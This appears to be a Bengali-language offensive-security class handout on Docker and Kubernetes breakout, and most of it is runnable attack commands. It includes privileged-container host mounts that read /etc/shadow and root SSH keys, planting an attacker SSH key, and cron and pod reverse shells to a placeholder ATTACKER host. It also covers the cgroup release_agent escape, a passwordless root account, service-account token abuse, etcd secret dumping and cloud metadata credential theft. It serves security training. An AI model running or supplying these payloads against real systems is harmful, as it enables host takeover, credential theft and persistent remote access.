# ক্লাস ০৩: Kubernetes & Docker Escape — Container Breakout, API Server Abuse 🐳

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Linux, Docker basics

---

## 🎯 এই ক্লাসে যা শিখব

- Container security architecture
- Docker escape techniques (privileged, volume mount, socket)
- Kubernetes attack surface
- K8s API server exploitation
- RBAC misconfigurations
- Service Account token abuse
- etcd database exploitation
- Pod escape to host
- Container image attack

---

## 🐳 Docker Escape Techniques

```bash
# ══════════════════════════════════════
# CHECK IF INSIDE CONTAINER
# ══════════════════════════════════════
cat /proc/1/cgroup         # docker → lines contain "docker"
ls /.dockerenv             # exists if inside docker
hostname                   # usually random hash
cat /proc/self/status | grep CapEff  # capability check

# ══════════════════════════════════════
# METHOD 1: PRIVILEGED CONTAINER ESCAPE
# ══════════════════════════════════════
# Check if privileged:
cat /proc/self/status | grep CapEff
# CapEff: 0000003fffffffff  → 0000003fffffffff = FULL privileges!

# Or simpler:
ip link add dummy0 type dummy 2>/dev/null && echo "PRIVILEGED!"

# Escape: mount host filesystem!
fdisk -l                            # find host disk (usually /dev/sda)
mkdir /tmp/host_root
mount /dev/sda1 /tmp/host_root
ls /tmp/host_root                   # this is the HOST filesystem!

# Now we can:
cat /tmp/host_root/etc/passwd       # host users
cat /tmp/host_root/etc/shadow       # host password hashes
cat /tmp/host_root/root/.ssh/id_rsa # host SSH key!

# Add our SSH key to host root:
echo "ssh-rsa AAAA... attacker@evil.com" >> /tmp/host_root/root/.ssh/authorized_keys
# Now: ssh root@HOST_IP  ← instant root!

# Or: write cron job on host:
echo "* * * * * root bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> \
    /tmp/host_root/etc/crontab
# Wait 1 minute → reverse shell as root from HOST!

# ══════════════════════════════════════
# METHOD 2: DOCKER SOCKET MOUNT
# ══════════════════════════════════════
# Check: is /var/run/docker.sock mounted?
ls -la /var/run/docker.sock
# → if exists inside container → GAME OVER!

# Control the host Docker daemon from inside container:
# Install docker client (if not present):
apt-get install -y docker.io 2>/dev/null
# Or download binary:
curl -fsSL https://download.docker.com/linux/static/stable/x86_64/docker-20.10.9.tgz \
    | tar xz && mv docker/docker /usr/local/bin/

# List host containers:
docker ps

# RUN PRIVILEGED CONTAINER from inside container:
docker run -it --privileged \
    -v /:/host \
    alpine /bin/sh

# Inside the new container → host filesystem at /host!
cat /host/etc/shadow  # host password hashes
chroot /host /bin/bash  # full host shell!

# ══════════════════════════════════════
# METHOD 3: VOLUME MOUNTS
# ══════════════════════════════════════
# Check mounted volumes:
mount | grep -v "proc\|sys\|dev\|cgroup\|tmpfs"
# Look for: /host, /etc, /root → sensitive host paths!

# If /etc mounted:
echo "hacker::0:0:root:/root:/bin/bash" >> /etc/passwd
# Then SSH as 'hacker' with no password!

# If /root mounted:
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys

# ══════════════════════════════════════
# METHOD 4: CAPABILITY ABUSE
# ══════════════════════════════════════
# CAP_SYS_PTRACE → attach to host process:
capsh --print | grep cap_sys_ptrace

# CAP_SYS_ADMIN → many escapes possible
capsh --print | grep cap_sys_admin

# Using CAP_SYS_ADMIN for cgroup escape:
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo "id > $host_path/output" >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output  # output from HOST!

# ══════════════════════════════════════
# METHOD 5: CONTAINER IMAGE ATTACKS
# ══════════════════════════════════════
# Extract secrets from container image layers:
docker save target-image > image.tar
tar -xf image.tar
# Examine each layer for hardcoded secrets:
for layer in */layer.tar; do
    tar -tf $layer | grep -i "secret\|key\|password\|env\|config"
done

# Dive tool (inspect image layers):
go install github.com/wagoodman/dive@latest
dive target-image
```

---

## ☸️ Kubernetes Exploitation

```bash
# ══════════════════════════════════════
# K8S RECON (from outside)
# ══════════════════════════════════════
# Common K8s ports:
# 6443: API server (HTTPS)
# 2379-2380: etcd
# 10250: Kubelet
# 10255: Kubelet read-only (insecure!)

# Check exposed API:
curl https://K8S_IP:6443/api --insecure
# If returns version info → unauthenticated access!

# Unauthenticated kubelet (port 10250):
curl https://K8S_IP:10250/pods --insecure
# Lists all pods if kubelet is anonymous!

# Execute in pods via kubelet:
curl -X POST https://K8S_IP:10250/run/NAMESPACE/POD/CONTAINER \
    --insecure \
    -d "cmd=id"
# → Code execution in container!

# ══════════════════════════════════════
# SERVICE ACCOUNT TOKEN ABUSE
# ══════════════════════════════════════
# From inside a pod:
# Token is at: /var/run/secrets/kubernetes.io/serviceaccount/token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
APISERVER=https://kubernetes.default.svc

# What can THIS service account do?
curl $APISERVER/api --cacert $CACERT \
    -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# List pods:
curl $APISERVER/api/v1/namespaces/default/pods \
    --cacert $CACERT -H "Authorization: Bearer $TOKEN"

# Create privileged pod (if allowed!):
cat > privesc.json << 'JSON'
{
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "pwned"},
    "spec": {
        "containers": [{
            "name": "pwned",
            "image": "alpine",
            "command": ["/bin/sh", "-c", "chroot /host bash -i >& /dev/tcp/ATTACKER/4444 0>&1"],
            "securityContext": {"privileged": true},
            "volumeMounts": [{"name": "host", "mountPath": "/host"}]
        }],
        "volumes": [{"name": "host", "hostPath": {"path": "/"}}]
    }
}
JSON

curl -X POST $APISERVER/api/v1/namespaces/default/pods \
    --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    --data @privesc.json
# → Pod runs on HOST with host filesystem mounted!

# ══════════════════════════════════════
# RBAC MISCONFIGURATION
# ══════════════════════════════════════
# Check your permissions with kubectl:
kubectl auth can-i --list              # what can I do?
kubectl auth can-i create pods         # can I create pods?
kubectl auth can-i get secrets         # can I read secrets?

# Enumerate RBAC:
kubectl get clusterroles -o yaml
kubectl get rolebindings --all-namespaces -o yaml

# Dangerous permissions:
# create pods → privileged pod escape
# get/list secrets → read all K8s secrets
# exec → execute in any pod
# update deployments → modify running apps
# bind clusterroles → give yourself admin!

# ══════════════════════════════════════
# ETCD ATTACK (if exposed)
# ══════════════════════════════════════
# etcd stores ALL k8s cluster data including secrets!
# Default: only accessible from master, no auth

# If etcd exposed (port 2379):
etcdctl --endpoints=http://ETCD_IP:2379 get / --prefix --keys-only

# Dump all secrets:
etcdctl --endpoints=http://ETCD_IP:2379 get /registry/secrets \
    --prefix | strings | grep -A2 password

# ══════════════════════════════════════
# TOOLS: AUTOMATED K8S AUDIT
# ══════════════════════════════════════
# kube-hunter (pentest from outside):
pip3 install kube-hunter
kube-hunter --remote K8S_IP
kube-hunter --cidr 10.0.0.0/24

# kube-bench (CIS benchmark check):
docker run --rm -v `pwd`:/host \
    aquasec/kube-bench:latest \
    --config-dir /opt/kube-bench/cfg

# kubeaudit (audit cluster):
go install github.com/Shopify/kubeaudit@latest
kubeaudit all -f kubeconfig.yaml

# RBAC-tool (RBAC analysis):
kubectl rbac-tool

# Kubernetes Threat Matrix (MITRE for K8s):
# https://microsoft.github.io/Threat-Matrix-for-Kubernetes/
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Always check for docker socket first
ls -la /var/run/docker.sock
# Most impactful single check in container security!

# Tip 2: Cloud metadata from inside container
# K8s pods often run on cloud VMs → hit cloud IMDS!
curl "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# Container in AWS EC2 → steal instance role credentials!

# Tip 3: Environment variables = treasure
env | sort
# API_KEY, DATABASE_URL, AWS_SECRET, TOKEN, PASSWORD...
# Containers commonly have secrets in environment!

# Tip 4: Kubernetes secrets in etcd are NOT encrypted by default!
# Even if encrypted: master node access = game over

# Tip 5: Use Deepce for container escape automation
curl -sL https://github.com/stealthcopter/deepce/raw/main/deepce.sh | sh
# Automatically checks for all escape vectors!

# Tip 6: Falco for detection (defense)
# If deploying K8s yourself: Falco detects:
# - Privileged container creation
# - Shell spawned in container
# - Sensitive file reads
```

---

## ✅ চেকলিস্ট

- [ ] Docker privileged container escape করেছি (lab)
- [ ] Docker socket দিয়ে host filesystem access করেছি
- [ ] Container image layers থেকে secrets extract করেছি
- [ ] kube-hunter দিয়ে K8s cluster audit করেছি
- [ ] Service account token দিয়ে K8s API query করেছি
- [ ] Privileged pod create করে host escape করেছি
- [ ] KubernetesDVWA বা Kubernetes Goat lab করেছি
- [ ] deepce script দিয়ে automated escape check করেছি
